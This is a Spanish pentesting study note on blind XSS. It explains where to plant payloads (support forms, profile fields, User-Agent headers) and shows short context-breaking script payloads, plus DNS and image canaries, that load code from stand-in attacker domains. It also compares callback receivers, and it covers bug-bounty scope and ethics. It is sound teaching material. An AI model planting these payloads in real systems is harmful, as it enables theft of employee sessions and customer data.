---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - Pentesting/Explotacion
  - XSS
Descripción: "El XSS que se dispara en una interfaz que no ves: siembra, atribución por campo, receptores de callback y el problema de no poder iterar sobre el contexto"
Fecha de actualización: 2026-12-11
Nota previa: "[[05 - Descubrimiento de XSS]]"
Nota siguiente: "[[07 - Evasión y ofuscación de XSS]]"
Area: "[[XSS.base|XSS]]"
---
<mark style="background: #ADCCFFA6;">Un `Blind XSS` es un XSS almacenado cuyo punto de ejecución está en una interfaz a la que no tienes acceso</mark>: el panel de administración, el visor de tickets de soporte, el CRM interno, el dashboard de logs, el cliente de correo del equipo de abuse. Tú rellenas un formulario público; el payload ejecuta días después, en el navegador de un empleado, dentro de una aplicación que ni sabías que existía.

Es la variante más rentable del tema y la que exige una metodología propia, porque <mark style="background: #FF5582A6;">rompe el bucle de retroalimentación sobre el que se construye todo lo demás</mark>. En [[04 - Contextos de inyección y el parser HTML|contextos de inyección]] la técnica era: envía canario, mira la respuesta, ajusta. Aquí no hay respuesta que mirar. No sabes en qué estado del parser cae tu entrada, ni si hay sanitizador, ni si hay CSP. Trabajas a ciegas y por probabilidad.

# Por qué paga tanto

Tres razones se multiplican entre sí:

- <mark style="background: #FFB86CA6;">El contexto de ejecución es privilegiado por definición</mark>. Quien abre un ticket de soporte es un agente con permisos sobre cuentas de clientes; quien revisa un registro de proveedor en el backoffice tiene acceso al panel de facturación. Un XSS que ejecuta ahí no vale lo que vale un XSS en el perfil de un usuario cualquiera.
- <mark style="background: #8000E1A6;">La superficie interna casi nunca está auditada</mark>. El front público ha pasado por escáneres, revisiones y un WAF; el panel interno se escribió en 2018, renderiza con `innerHTML` y nadie lo ha mirado porque "solo lo usan empleados".
- **Dispara sin interacción tuya y sin ingeniería social.** A diferencia del [[02 - XSS Reflejado|reflejado]], no necesitas que nadie haga clic en tu enlace: el empleado abre el registro porque es su trabajo.

> [!important]+ El escalado natural es el pivote
> Un blind XSS confirmado rara vez se queda en el `alert`. Como ejecuta dentro de la sesión de un empleado y en el origen de una aplicación interna, es el punto de partida exacto de la [[00 - Introducción a la explotación XSS avanzada|explotación XSS avanzada]]: enumerar la app interna desde dentro, leer su API, encadenar a otra vulnerabilidad que desde fuera era inalcanzable. Al reportar, la cadena vale mucho más que el callback.

# Dónde se siembra

La regla: <mark style="background: #ADCCFFA6;">cualquier dato que un humano de la empresa vaya a leer en una pantalla distinta de la que tú usas</mark>. En orden aproximado de rendimiento:

| Superficie | Quién lo lee después |
| - | - |
| Formularios de contacto, soporte, abuso, "reportar un problema" | Agente de soporte, equipo de abuse |
| Campos de perfil (nombre, apellidos, empresa, dirección, bio, cargo) | Backoffice de clientes, CRM |
| Nombre de fichero subido, metadatos EXIF, nombre de documento | Visor interno, moderación de contenido |
| Reseñas, comentarios, solicitudes de registro pendientes de aprobación | Panel de moderación |
| Campos de facturación, razón social, concepto de pago | Administración, ERP |
| **Cabeceras HTTP**: `User-Agent`, `Referer`, `X-Forwarded-For`, `Origin` | <mark style="background: #FFB8EBA6;">Dashboards de analítica, visores de logs, paneles de seguridad</mark> |
| Motivo de cancelación, respuesta a encuesta, campo "otros" | Equipo de producto |

> [!warning]+ Las cabeceras son el vector olvidado
> Sembrar el `User-Agent` es gratis y alcanza una clase de aplicación —el visor de logs, el SIEM, el panel de analítica— que ningún formulario público toca. Basta configurar el payload como User-Agent del proxy y navegar con normalidad: cada petición siembra. El coste es nulo y el contexto de ejecución potencial es el de un analista de seguridad. Mismo razonamiento para `Referer` y `X-Forwarded-For`.

# El problema real: atribución

Aquí es donde falla la mayoría. Si siembras el mismo payload en 150 campos de 12 aplicaciones y tres semanas después recibes **un** callback, tienes un hallazgo que no sabes reproducir — y un hallazgo irreproducible no se paga.

<mark style="background: #FF5582A6;">Cada semilla tiene que llevar su identificador</mark>. Se codifica en la propia URL del script, que es lo único que viaja de vuelta:

```html
<script src="https://xss.tudominio.com/s/acme-support-subject"></script>
<script src="https://xss.tudominio.com/s/acme-profile-lastname"></script>
<script src="https://xss.tudominio.com/s/acme-ua-login"></script>
```

Al llegar la peticion a `/s/acme-profile-lastname` sabes exactamente qué campo de qué aplicación disparó. Lleva además un registro externo —una hoja de cálculo basta— con la fecha de siembra, la URL del formulario, el valor exacto enviado y el identificador. <mark style="background: #8000E1A6;">El cuaderno de siembra es la mitad del trabajo</mark>; sin él, el callback es anecdótico.

# Diseño del payload

Tres restricciones condicionan la forma, y todas vienen de la ceguera.

**1. Context-agnostic.** No sabes si caes en el cuerpo, en un atributo o en un `<script>`, así que el payload lleva prefijos que rompen varios contextos a la vez. El patrón mínimo útil:

```html
"><script src=//x.yz/1></script>
'><script src=//x.yz/1></script>
</textarea><script src=//x.yz/1></script>
```

**2. Corto.** Los campos reales tienen límites de longitud (un `VARCHAR(64)`, un `maxlength` en el backoffice) y <mark style="background: #FFB8EBA6;">un payload truncado no ejecuta pero sí quema la semilla</mark>. De ahí el dominio corto, el `//` sin esquema y la ruta de un carácter. Si el campo es muy estrecho, el vector sin `<script>`:

```html
"onmouseover=import('//x.yz/1')
```

**3. Externo, no inline.** El payload inyectado **carga** el código real desde tu servidor en lugar de contenerlo. Eso te permite reescribir el exploit meses después sin volver a sembrar: la semilla ya está en su base de datos y cada vez que un empleado abre ese registro, trae tu versión actual.

> [!warning]+ La CSP del panel interno es el fallo número uno
> `<script src>` necesita que la CSP del panel interno permita tu origen, y muchos paneles modernos la tienen aunque la app pública no. <mark style="background: #FF5582A6;">Si tu `<script src>` no carga, no significa que no haya XSS: significa que no has recibido el callback</mark>. Siembra en paralelo un canario que no dependa de `script-src`:
> ```html
> "><link rel=dns-prefetch href="//c1.x.yz">
> "><img src="//c1.x.yz/p.png">
> ```
> Si recibes la petición DNS o de imagen pero no la del script, hay inyección de HTML con CSP de por medio — un hallazgo distinto y perfectamente reportable, que además te dice que toca [[05 - Bypass de CSP|buscar un bypass de CSP]].

# Receptores: qué elegir

| Receptor | Qué te da | Cuándo |
| - | - | - |
| **XSS Hunter Express** ([`mandatoryprogrammer/xsshunter-express`](https://github.com/mandatoryprogrammer/xsshunter-express)) | Informe completo: cookies no-`HttpOnly`, DOM, URL, `localStorage`, captura de pantalla, IP y `User-Agent` de la víctima | El estándar para blind XSS en bug bounty. Self-hosted en Docker |
| **ezXSS** ([`ssl/ezXSS`](https://github.com/ssl/ezXSS)) | Equivalente, con panel propio y alertas por correo/Telegram | Alternativa a XSS Hunter; igual de cómoda de desplegar |
| **Interactsh** ([ProjectDiscovery](https://github.com/projectdiscovery/interactsh)) | Solo el *callback* (DNS/HTTP), sin datos del contexto | Canario rápido y para la señal DNS que atraviesa CSP |
| **Burp Collaborator** | Callback con TLS válido y DNS público, integrado en Burp | Si ya trabajas en Burp y solo quieres confirmar |
| **Servidor propio** | Control total del logging y del exploit | Cuando vas a encadenar y necesitas iterar el payload |

> [!info]+ El servicio alojado original ya no existe
> `xsshunter.com`, el servicio de Matthew Bryant, <mark style="background: #FFB8EBA6;">se cerró el 1 de febrero de 2023</mark> (su autor citó el coste y el riesgo de custodiar datos ajenos), y con él el dominio `xss.ht` que aparece en guías antiguas. Hoy el camino es **self-hosted** con `xsshunter-express` o `ezXSS`; existe además una instancia comunitaria en `xsshunter.trufflesecurity.com` que *PayloadsAllTheThings* referencia, pero <mark style="background: #FF5582A6;">enviar datos de la víctima a infraestructura de un tercero es una decisión que hay que pensar</mark>, no un detalle de comodidad. Fuente: [PayloadsAllTheThings — XSS Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/README.md).

# Qué exfiltrar, y dónde está el límite

El payload por defecto de estas herramientas captura pantalla y DOM. <mark style="background: #FFB86CA6;">Eso significa que vas a recibir datos personales de clientes reales y la pantalla de trabajo de un empleado que no ha consentido nada</mark>. Dos consecuencias prácticas:

- **Lee las reglas del programa antes de sembrar.** Muchos programas de bug bounty prohíben explícitamente capturar datos de terceros o acceder a cuentas ajenas; un blind XSS con captura de pantalla del panel de soporte puede incumplirlo aunque la vulnerabilidad sea legítima. La forma segura de demostrarlo es el **callback más el `document.domain` y la URL**: prueba suficiente de ejecución en un origen interno, sin volcar datos de nadie.
- **Minimiza y purga.** Si el informe no necesita el DOM completo, desactívalo en la configuración del receptor. Lo que no recoges no lo tienes que custodiar ni borrar después.

> [!danger]+ No persigas el pivote sin autorización explícita
> La tentación es inmediata: ya tienes ejecución en el panel interno, así que enumeras su API y encadenas. <mark style="background: #FF5582A6;">Eso es acceso no autorizado a sistemas internos salvo que el scope lo cubra por escrito</mark>. En un pentest con alcance definido, adelante. En bug bounty, confirma, reporta e indica el potencial de escalado en el apartado de impacto — no lo ejecutes.

# Los falsos positivos de la ceguera

Dos causas de callback que no son el hallazgo que crees:

- <mark style="background: #ADCCFFA6;">El escáner de la propia empresa</mark>. Muchas organizaciones pasan un crawler o un escáner DAST sobre su contenido almacenado; si ejecuta JavaScript, disparará tu payload desde una IP del datacenter y con un `User-Agent` de herramienta. Mira siempre la IP y el `User-Agent` del callback: un navegador real con resolución de pantalla de portátil y una URL interna es señal; un `HeadlessChrome` desde una IP de AWS, probablemente no.
- **Tu propio tráfico.** Si visitas la página donde sembraste con el navegador equivocado, el callback es tuyo. Compara el `document.domain` y la URL reportada con las que tú puedes alcanzar.

# Paciencia y mantenimiento

Un blind XSS puede tardar **semanas** en disparar: depende de que alguien abra ese registro. Eso impone una disciplina poco glamurosa: <mark style="background: #8000E1A6;">la infraestructura tiene que seguir en pie cuando el callback llegue</mark>. Dominio renovado, certificado válido (un `<script src>` HTTPS contra un certificado caducado falla en silencio), receptor con persistencia y alertas que te lleguen. Más de un hallazgo se pierde porque el VPS se apagó el mes anterior.

El lado defensivo cierra el círculo: el blind XSS se previene con la misma codificación por contexto que el resto, pero se **detecta** sobre todo en el panel interno, que es donde nadie mira — ver [[12 - Detección y telemetría de XSS]].

Conocido ya el repertorio de descubrimiento, el siguiente obstáculo son los filtros que impiden que el payload llegue intacto: [[07 - Evasión y ofuscación de XSS]].

> [!info]+ Fuentes de referencia
> - [xsshunter-express](https://github.com/mandatoryprogrammer/xsshunter-express) · [ezXSS](https://github.com/ssl/ezXSS) · [Interactsh](https://github.com/projectdiscovery/interactsh)
> - [PayloadsAllTheThings — XSS Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/README.md) — payloads de blind XSS y receptores vigentes.
> - [PortSwigger — Stored XSS](https://portswigger.net/web-security/cross-site-scripting/stored) — base del almacenado del que el blind es un caso.
